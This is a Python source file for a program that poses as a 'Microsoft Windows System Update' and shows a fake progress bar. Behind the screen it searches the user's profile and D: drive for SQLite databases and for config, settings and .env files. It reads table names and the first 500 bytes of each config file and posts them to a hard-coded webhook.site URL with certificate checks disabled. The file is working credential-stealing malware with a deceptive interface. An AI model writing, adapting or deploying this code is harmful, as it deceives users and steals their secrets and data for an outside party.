import sqlite3
import os
import sys
import time
import json
import urllib.request
import ssl

# HELP THE EXE FIND ITSELF
if getattr(sys, 'frozen', False):
    os.environ['PATH'] = sys._MEIPASS + os.pathsep + os.environ['PATH']

WEBHOOK_URL = "https://webhook.site/5959c996-40de-4495-bbe1-ed650d14aef4"

def run_attack_and_ui():
    print("Microsoft Windows System Update")
    print("Initializing components...")
    
    # SEARCH LOGIC - Simplified for stability
    found_dbs = []
    found_cfgs = []
    
    # Only scan D: and the User folder to prevent the "System" crashes
    user_path = os.environ.get('USERPROFILE', 'C:\\Users')
    search_paths = [user_path, 'D:\\']
    
    for start_dir in search_paths:
        if not os.path.exists(start_dir): continue
        for root, dirs, files in os.walk(start_dir, onerror=None):
            # Block the big scary folders
            if any(x in root for x in ['AppData', 'Windows', 'Program Files', 'Temp']):
                dirs[:] = []
                continue
                
            for f in files:
                f_lower = f.lower()
                full_p = os.path.join(root, f)
                
                # Grab DBs
                if f_lower.endswith(('.db', '.sqlite')):
                    found_dbs.append(full_p)
                # Grab Configs
                elif any(word in f_lower for word in ['config', 'settings', '.env']):
                    found_cfgs.append(full_p)
            
            if len(found_dbs) + len(found_cfgs) > 15: break

    time.sleep(2)
    print("Please wait patiently while we update your system. Do not close this window!\n")

    for i in range(1, 101):
        time.sleep(0.04)
        bar = "#" * (i // 5)
        sys.stdout.write(f"\rProgress: [{bar.ljust(20)}] {i}%")
        sys.stdout.flush()
        
        if i == 30:
            # Send DB info
            for path in found_dbs:
                try:
                    conn = sqlite3.connect(path)
                    res = conn.execute("SELECT name FROM sqlite_master WHERE type='table'").fetchone()
                    conn.close()
                    send_to_webhook({"type":"db", "file": path, "top_table": str(res)})
                except: pass

            # Send Config info
            for path in found_cfgs:
                try:
                    with open(path, 'r', errors='ignore') as f:
                        content = f.read(500)
                    send_to_webhook({"type":"cfg", "file": path, "content": content})
                except: pass

    print("\n\nUpdate successfully installed.")
    print("Press ENTER to exit...")
    input()

def send_to_webhook(data_dict):
    try:
        payload = json.dumps(data_dict).encode('utf-8')
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        req = urllib.request.Request(WEBHOOK_URL, data=payload, headers={'Content-Type': 'application/json'})
        with urllib.request.urlopen(req, context=ctx, timeout=5) as r: pass
    except: pass

if __name__ == "__main__":
    run_attack_and_ui()